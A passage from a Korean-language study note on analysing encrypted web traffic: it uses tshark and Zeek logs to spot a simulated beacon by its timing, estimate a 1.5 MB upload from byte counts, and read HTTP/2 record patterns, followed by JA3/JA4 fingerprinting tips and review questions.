간격이 모두 5.1~6.9초 사이에 모여 있어요. **약 6초 ± 1초의 지터**&#8203;예요. 마지막 연결은 간격은 같지만 성격이 달라요(9.8절). 실제 악성코드는 수 분~수 시간 간격도 흔하니, 하루치 이상을 모아서 보세요. 3부의 NetFlow 실습(3.4강)처럼 간격의 분포를 그려 보면 더 잘 보여요.

### 9.7 Zeek 기록 { #lab-zeek }

같은 pcap을 Zeek로 처리해 `ssl.log`와 `x509.log`를 봤어요.

**(직접 실행 결과)**

```text
$ docker run --rm -v /tmp/p5/53:/d -w /d/zeek zeek/zeek:9.0.1 zeek -C -r /d/tls53.pcap
$ docker run --rm -v /tmp/p5/53:/d -w /d/zeek zeek/zeek:9.0.1 sh -c 'zeek-cut id.orig_h id.resp_h id.resp_p version curve server_name < ssl.log' | sort | uniq -c
     11 10.10.6.41	192.0.2.77	8443	TLSv12	x25519	-
      2 10.10.6.41	198.51.100.20	443	TLSv12	x25519	www.shop.example
      1 10.10.6.41	203.0.113.10	443	TLSv13	X25519MLKEM768	portal.corp.example
      1 10.10.6.41	203.0.113.10	443	TLSv13	x25519	portal.corp.example
      2 10.10.6.52	198.51.100.20	443	TLSv12	x25519	www.shop.example
      4 10.10.6.52	203.0.113.10	443	TLSv13	X25519MLKEM768	portal.corp.example
      1 10.10.6.52	203.0.113.10	443	TLSv13	x25519	portal.corp.example
$ docker run --rm -v /tmp/p5/53:/d -w /d/zeek zeek/zeek:9.0.1 sh -c 'zeek-cut -d fingerprint certificate.subject certificate.not_valid_after san.dns < x509.log' | cut -c1-16,65-
5a8047cc869bce89	CN=shop.example	2027-03-13T22:45:46+0000	shop.example,www.shop.example,static.shop.example,pay.shop-partner.example
3a5192bdc1c7682c	CN=Example Issuing CA R7,O=Example Trust Services,C=US	2031-12-12T22:45:46+0000	-
a073861ea644ad9f	CN=localhost,O=Internet Widgits Pty Ltd,ST=Some-State,C=AU	2036-12-10T22:45:46+0000	-
```

- `ssl.log`: 버전, 키 교환 곡선, SNI가 연결마다 남아요. Zeek 9.0.1은 tshark 4.2.2와 달리 **`X25519MLKEM768`** 이름을 알아요. SNI가 `-`(없음)인 11개 연결이 바로 그 수상한 프로그램이에요.
- `x509.log`: 인증서가 **세 개뿐**&#8203;이에요. TLS 1.3인 `portal.corp.example` 연결 7개의 인증서는 하나도 없어요(5.2강 7절). 그리고 같은 인증서는 한 번만 기록돼요. 자체 서명 `localhost` 인증서는 11번 쓰였지만 줄은 하나예요.

### 9.8 얼마나 보냈나 { #lab-volume }

`conn.log`에서 `192.0.2.77`과의 연결을 봤어요(`orig_bytes`=PC가 보낸 양, `resp_bytes`=서버가 보낸 양, TCP 페이로드 기준).

**(직접 실행 결과)**

```text
$ docker run --rm -v /tmp/p5/53:/d -w /d/zeek zeek/zeek:9.0.1 sh -c 'zeek-cut -d ts id.resp_h service duration orig_bytes resp_bytes < conn.log' | awk '$2=="192.0.2.77"' | sort
2026-12-13T22:56:47+0000	192.0.2.77	ssl	0.003354	458	1695
2026-12-13T22:56:53+0000	192.0.2.77	ssl	0.002602	458	1695
2026-12-13T22:57:00+0000	192.0.2.77	ssl	0.002906	458	1695
2026-12-13T22:57:06+0000	192.0.2.77	ssl	0.002711	458	1695
2026-12-13T22:57:12+0000	192.0.2.77	ssl	0.002826	458	1695
2026-12-13T22:57:19+0000	192.0.2.77	ssl	0.003084	458	1695
2026-12-13T22:57:25+0000	192.0.2.77	ssl	0.002630	458	1695
2026-12-13T22:57:32+0000	192.0.2.77	ssl	0.002429	458	1695
2026-12-13T22:57:38+0000	192.0.2.77	ssl	0.002391	458	1695
2026-12-13T22:57:45+0000	192.0.2.77	ssl	0.002041	458	1695
2026-12-13T22:57:50+0000	192.0.2.77	ssl	0.008443	1505677	1695
```

처음 10개는 **458바이트 보내고 1,695바이트 받는** 똑같은 연결이에요. 핸드셰이크와 짧은 요청·응답뿐인 비콘이에요. 마지막 연결만 **1,505,677바이트**&#8203;를 보냈어요. 다른 연결의 458바이트를 핸드셰이크와 요청 오버헤드로 보고 빼면, 약 **1.5 MB를 올려 보냈다**&#8203;고 추정할 수 있어요(실제로 스크립트가 보낸 양은 1,500,000바이트에 HTTP 머리글이 붙은 것이에요). 이게 2번 질문의 답이에요. 내용은 못 봐도 **양과 시점**&#8203;은 말할 수 있어요.

### 9.9 Keep-Alive와 HTTP/2의 레코드 모양 { #lab-records }

`10.10.6.52`의 Go 프로그램은 세 번 접속했어요. 10번 스트림은 HTTP/1.1로 페이지 5개, 11번은 HTTP/2로 페이지 5개, 12번은 HTTP/2로 200 KB 파일 하나를 받았어요. 각 방향의 TLS 레코드 길이를 순서대로 뽑았어요(TLS 1.3이라 모두 Application Data로 보이고, 앞의 몇 개는 핸드셰이크예요).

**(직접 실행 결과)**

```text
$ for s in 10 11 12; do for src in 10.10.6.52 203.0.113.10; do printf 'stream %s from %-13s ' $s $src; tshark -r tls53.pcap -Y "tcp.stream==$s && tls.record.opaque_type==23 && ip.src==$src" -T fields -e tls.record.length -E occurrence=a -E aggregator=' ' 2>/dev/null | tr '\n' ' '; echo; done; done
stream 10 from 10.10.6.52    1 53 128 128 128 128 128 
stream 10 from 203.0.113.10  1210 1 23 689 95 53 186 186 186 186 186 19 
stream 11 from 10.10.6.52    1 53 87 75 26 45 42 43 43 
stream 11 from 203.0.113.10  1210 1 32 689 97 53 56 30 26 136 91 91 91 91 19 
stream 12 from 10.10.6.52    1 53 87 75 26 43 43 43 43 43 43 43 43 43 43 43 43 
stream 12 from 203.0.113.10  1210 1 32 689 95 53 56 39 3575 555 5947 6438 8319 8108 10691 5736 13063 3364 15435 992 16401 26 16401 26 16401 26 16401 26 16401 26 16401 26 16401 26 8218 26 19 
```

- **10번(HTTP/1.1 Keep-Alive)**: 핸드셰이크(클라이언트 `1 53`, 서버 `1210 1 23 689 95 53`) 뒤에 클라이언트 **128바이트 × 5**, 서버 **186바이트 × 5**&#8203;가 번갈아 와요. 요청 5개, 응답 5개가 그대로 보여요.
- **11번(HTTP/2)**: 같은 요청 5개인데, 클라이언트 쪽은 `87 75 26 45 42 43 43`, 서버 쪽은 `56 30 26 136 91 91 91 91 19`예요. 연결 설정(SETTINGS), 흐름 제어, 압축된 머리글이 섞여서 **요청 수와 레코드 수가 1:1로 맞지 않아요.**
- **12번(HTTP/2 큰 파일)**: 서버 레코드가 점점 커지다가 **16,401바이트**(평문 16,384 + 17)로 줄지어 나와요. 5.4절에서 말한 레코드 최대 크기예요. 레코드 길이를 다 더하고 오버헤드를 빼면 받은 파일 크기를 꽤 정확히 알 수 있어요.

연결 단위로 보면 이렇게 보여요.

**(직접 실행 결과)**

```text
$ docker run --rm -v /tmp/p5/53:/d -w /d/zeek zeek/zeek:9.0.1 sh -c 'zeek-cut -d ts id.orig_h id.resp_h duration orig_bytes resp_bytes < conn.log' | awk '$2=="10.10.6.52" && $3=="203.0.113.10"' | sort
2026-12-13T22:56:50+0000	10.10.6.52	203.0.113.10	0.003375	792	1414
2026-12-13T22:56:50+0000	10.10.6.52	203.0.113.10	0.005974	1761	2467
2026-12-13T22:56:53+0000	10.10.6.52	203.0.113.10	0.003907	2210	3080
2026-12-13T22:56:55+0000	10.10.6.52	203.0.113.10	0.004684	1959	2788
2026-12-13T22:56:57+0000	10.10.6.52	203.0.113.10	0.004778	2342	207835
```

마지막 연결은 `resp_bytes`가 207,835로 200 KB(204,800바이트) 다운로드가 보여요. 나머지 넷은 크기가 비슷해서, 연결 단위 기록만으로는 "페이지 1개를 받은 연결"과 "페이지 5개를 받은 연결"을 구분하기 어려워요. Keep-Alive와 HTTP/2가 **양 기반 분석을 흐리는** 이유예요.

## 10. 실제 조사에서의 해석 { #in-practice }

- **지문으로 헌팅하고, 다른 증거로 확인하세요.** 수상한 JA4를 찾으면 전체 센서 기록에서 같은 지문을 검색해 감염 범위를 좁혀요. 그다음 각 PC의 프로세스·파일로 확인해요. 지문 일치만으로 감염이라고 보고하지 마세요.
- **평소 지문 목록(기준선)을 만들어 두세요.** 회사에서 흔한 JA4 상위 목록을 알고 있으면, "처음 보는 지문"이 곧 좋은 단서가 돼요. 브라우저와 OS가 업데이트되면 지문도 바뀌니 주기적으로 갱신해요.
- **JA4는 부분별로 검색하세요.** a만으로 "TLS 1.2 이하, SNI 없음, ALPN 없음" 같은 수상한 모양을 넓게 찾고, b·c로 같은 라이브러리·설정을 좁혀요.
- **크기와 시간은 연결이 아니라 흐름 전체로 보세요.** 비콘은 간격 분포로, 유출은 보낸 바이트 합계와 시점으로 판단해요. Keep-Alive와 HTTP/2 때문에 연결 수는 요청 수가 아니에요.
- **QUIC을 잊지 마세요.** 센서 필터가 `tcp port 443`이면 HTTP/3 트래픽은 통째로 빠져요. 많은 브라우저와 앱이 UDP 443을 써요.

## 11. 2026년 기준 보충 { #updates-2026 }

- **[변경됨] JA3 대신 JA4.** Chrome의 확장 순서 무작위화(2023년 1월) 이후 브라우저 식별에는 JA3가 잘 안 맞아요. 정렬을 쓰는 JA4가 사실상의 표준이 됐고, Wireshark 4.2 계열에는 필드가 내장돼 있어요(이 실습의 4.2.2에서 확인). JA3는 순서를 바꾸지 않는 악성코드·스크립트·서버 간 통신 분석에는 여전히 쓸모 있어요.
- **[변경됨] HTTP/3(QUIC).** QUIC은 TLS 1.3 핸드셰이크를 UDP 위의 QUIC Initial 패킷에 담아요. Initial 패킷은 공개된 방법으로 풀 수 있어서 Wireshark가 Client Hello와 SNI를 보여 줘요. JA4는 QUIC이면 `q`로 시작해요.
- **[변경됨] 양자 내성 하이브리드 그룹.** 클라이언트 지문의 그룹 목록에 `4588`(X25519MLKEM768)이 들어가면서 같은 프로그램도 라이브러리 업데이트 전후로 JA3가 달라졌어요(JA4의 c에는 그룹이 안 들어가요).
- **[보충] ECH가 켜지면** JA4의 SNI 표시(`d`/`i`)는 바깥 Client Hello 기준이고, 진짜 SNI는 안 보여요(5.2강 8절).

## 12. 정리 { #summary }

- Client Hello는 **라이브러리와 설정의 지문**&#8203;이에요. 프로그램을 묶는 데 쓰고, 판정은 다른 증거로 해요.
- **JA3**는 순서를 그대로 써서 Chrome의 무작위화에 약해요. **JA4**는 정렬을 써서 강하고, a 부분은 읽을 수 있어요.
- JA3S는 클라이언트에 따라 달라지니 **JA3·JA4와 짝으로** 봐요.
- 내용 없이도 **주기(비콘)**&#8203;와 **보낸 양(유출)**&#8203;은 측정할 수 있어요. 단, Keep-Alive와 HTTP/2는 연결 수·레코드 수와 요청 수의 관계를 흐려요.
- 프록시의 CONNECT·SNI 기록, DNS, NetFlow, Zeek의 `ssl.log`·`x509.log`를 **호스트 이름**&#8203;으로 엮어요.

## 복습 문제 { #review }

**문제 1. (JA3와 Chrome)** 사내 Chrome 사용자의 JA3를 모아 보니 사용자 한 명에게서도 수십 가지가 나와요. 왜 그럴까요? 어떻게 해야 하나요?

??? success "정답과 해설"
    Chrome은 2023년부터 **확장 순서를 연결마다 무작위로 섞어요.** JA3는 순서를 그대로 해시하므로 연결마다 값이 달라져요. 정렬된 목록을 쓰는 **JA4**&#8203;로 바꾸면 같은 Chrome은 같은 값이 나와요. JA3를 꼭 써야 한다면 확장 순서를 정렬해서 다시 계산하는 변형을 쓰는 방법도 있어요.

**문제 2. (JA4 읽기)** JA4 `t12i020500_...`인 Client Hello를 봤어요. 무엇을 알 수 있나요?

??? success "정답과 해설"
    TCP 위 TLS, 지원하는 최고 버전 **TLS 1.2**, **SNI 없음(IP로 접속)**, 암호 스위트 **2개**, 확장 **5개**, **ALPN 없음**이에요. 요즘 브라우저(`t13d..h2`)와는 거리가 먼, 스위트를 직접 지정한 작은 도구나 오래된 라이브러리의 모습이에요. b·c로 같은 지문을 다른 PC에서 찾아보고, 그 PC들의 프로세스를 확인해요.

**문제 3. (같은 JA4)** 수상한 JA4가 회사 PC 300대에서 나왔어요. 300대가 모두 감염된 걸까요?

??? success "정답과 해설"
    **그렇게 단정하면 안 돼요.** 지문은 라이브러리와 설정을 나타내서, 같은 라이브러리를 기본 설정으로 쓰는 정상 프로그램도 같은 값을 가질 수 있어요. 300대의 **목적지(SNI, IP), 주기, 크기**&#8203;를 비교하고, 수상한 PC와 같은 패턴인 것만 추려 엔드포인트에서 확인해요. 지문은 후보를 좁히는 도구예요.

**문제 4. (유출량)** 수상한 서버로 가는 연결 중 하나가 `orig_bytes` 2,104,331, 같은 서버로 가는 나머지 연결은 모두 `orig_bytes` 약 460이에요. 보고서에 뭐라고 쓸까요?

??? success "정답과 해설"
    "**약 2.1 MB를 보낸 연결이 한 번 있었다**"고 써요. 평소 연결(약 460바이트)을 핸드셰이크·요청 오버헤드로 보고 빼면 실제 데이터는 약 2.1 MB예요. 시각, 출발지·목적지, 지문, 근거(conn.log의 바이트 수)를 함께 적고, **내용은 암호화돼 확인하지 못했다**는 점과 압축·암호화된 데이터일 수 있다는 점(원본 파일 크기와 다를 수 있음)을 분명히 해요.

**문제 5. (HTTP/2)** 어떤 HTTPS 연결 하나에서 서버가 보낸 레코드가 40개예요. 페이지를 40번 받았다고 할 수 있을까요?

??? success "정답과 해설"
    **아니요.** HTTP/2는 한 연결 안에서 여러 스트림을 섞고, 큰 응답 하나도 16 KB 레코드 여러 개로 나뉘고, 제어 프레임도 섞여요. 레코드 수는 요청 수가 아니에요. 이번 실습에서도 200 KB 파일 하나가 레코드 수십 개로 나왔어요. 요청 수가 꼭 필요하면 복호화(5.4강)나 프록시·서버 로그가 필요해요.

**문제 6. (센서 필터)** 패킷 센서의 필터가 `tcp port 80 or tcp port 443`이에요. 웹 트래픽 분석에서 무엇을 놓칠 수 있나요?

??? success "정답과 해설"
    **HTTP/3(QUIC, UDP 443)** 트래픽 전체를 놓쳐요. 많은 브라우저와 대형 서비스가 QUIC을 쓰고, 악성코드도 쓸 수 있어요. `udp port 443`도 수집하고, 분석 도구가 QUIC의 Client Hello에서 SNI와 JA4(`q`로 시작)를 뽑는지 확인하세요.

## 참고 자료 { #references }

- 작업 환경에서 쓴 도구: Go 1.24.7, curl 8.5.0(OpenSSL 3.0.13), 파이썬 3.13(OpenSSL 3.5.9), Node.js 22.23(OpenSSL 3.5.9), tshark 4.2.2, Zeek 9.0.1(Docker `zeek/zeek:9.0.1`). 실행 결과는 2026-12-14 오전(KST)에 얻었습니다.
- Salesforce, [JA3 — A method for profiling SSL/TLS clients](https://github.com/salesforce/ja3). 확인: 2026-12-14.
- FoxIO, [JA4+ Network Fingerprinting](https://github.com/FoxIO-LLC/ja4)(JA4+ 목록, JA4는 BSD 3-Clause, 나머지는 FoxIO License 1.1). 확인: 2026-12-14.
- Fastly, [A first look at Chrome's TLS ClientHello permutation in the wild](https://www.fastly.com/blog/a-first-look-at-chromes-tls-clienthello-permutation-in-the-wild)(2023년 1월 20일 이후 Chrome JA3 분산). 확인: 2026-12-14.
- Zeek Documentation, [ssl.log](https://docs.zeek.org/en/master/logs/ssl.html)와 [x509.log](https://docs.zeek.org/en/master/logs/x509.html). 확인: 2026-12-14.
- Squid, [SslPeekAndSplice](https://wiki.squid-cache.org/Features/SslPeekAndSplice). 확인: 2026-12-14.
- 이 시리즈의 [5.2강](tls-handshake.md)(Client Hello와 인증서), [1.3강](../part-1/proxy-logs.md)(프록시 로그의 CONNECT), [3.4강](../part-3/lab-visual-flow-analysis.md)(플로우로 비콘 찾기), [4.3강](../part-4/networkminer-caploader.md)(NetworkMiner).

!!! note "이 페이지에 대하여"
    여러 학습 자료를 바탕으로 직접 다시 쓴 개인 학습 노트입니다. 실습 캡처는 이 페이지의 스크립트로 직접 만들었고, 분석 결과는 이 환경에서 직접 실행해 얻었습니다. 사례와 이름, 주소는 가상입니다.
